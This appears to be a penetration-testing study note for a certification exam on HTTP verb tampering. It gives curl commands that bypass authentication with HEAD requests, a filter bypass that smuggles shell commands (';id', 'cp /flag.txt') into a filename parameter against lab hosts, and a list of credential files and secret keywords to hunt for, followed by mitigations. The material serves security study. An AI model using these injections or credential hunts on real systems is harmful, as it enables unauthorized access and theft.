```markdown
---
tags:
  - cpts
  - penetration-testing
  - http-verb-tampering
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# HTTP Verb Tampering

> **🎯 Objective:** Exploiting web servers to bypass authentication and security controls using unexpected HTTP methods.

## 📋 Overview

HTTP Verb Tampering attacks exploit web servers that accept many HTTP verbs and methods. These attacks can bypass web application authorization mechanisms or security controls by sending malicious requests using unexpected HTTP methods.

**Key Concepts:**
- Insecure Web Server Configurations
- Insecure Application Coding
- HTTP Method Enumeration

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
curl -i http://target.com/admin/
```

### Service-Specific Enumeration
```bash
curl -i -X OPTIONS http://target.com/admin/reset.php
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Bypassing Basic Authentication | Unauthorized access to protected resources | High |
| Security Filter Bypass | Command injection and file manipulation | Critical |

### Misconfiguration Checklist
- [ ] Insecure Web Server Configurations
- [ ] Insecure Application Coding
- [ ] Missing HTTP Method Validation

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Bypassing Basic Authentication
```bash
# Original GET request (blocked)
curl -i http://target.com/admin/reset.php

# HEAD request bypass
curl -i -X HEAD http://target.com/admin/reset.php
```

### Attack Vector 2: Security Filter Bypass
```bash
# POST request (blocked by filter)
curl -X POST http://target.com/ -d "filename=test;id"

# GET request (bypasses filter)
curl "http://target.com/?filename=test;id"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Execute reset function with HEAD method
curl -i -X HEAD http://94.237.50.221:38391/admin/reset.php
```

### Persistence & Lateral Movement
```bash
# Use payload to copy flag file
curl "http://94.237.57.115:43846/?filename=file;%20cp%20/flag.txt%20./"
```

---

## 🗺️ Exam Mental Model

```text
HTTP Verb Tampering -> Discovery & Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] HTTP Verb Tampering Rule of Thumb
> Always test for unexpected HTTP methods and validate input across all methods.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Bypassing Basic Authentication | Monitor 401 Unauthorized responses | Restrict allowed HTTP methods globally |
| Security Filter Bypass | Log unusual HTTP method requests | Apply consistent security controls across all methods |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Test for unexpected HTTP methods to identify vulnerabilities.
> 2. Ensure comprehensive input validation and authentication checks.
> 3. Monitor logs for suspicious activity related to HTTP method usage.

---

## 🔗 Related Topics

- [[HTTP Method Enumeration]]
- [[Web Application Security]]
- [[Authentication Bypass]]

---

## 🧪 Practice

- [ ] HTB Room: File Manager Authentication Bypass
- [ ] CTF Challenge: Command Injection Filter Bypass
- [ ] Reproduce exploit manually without tools
```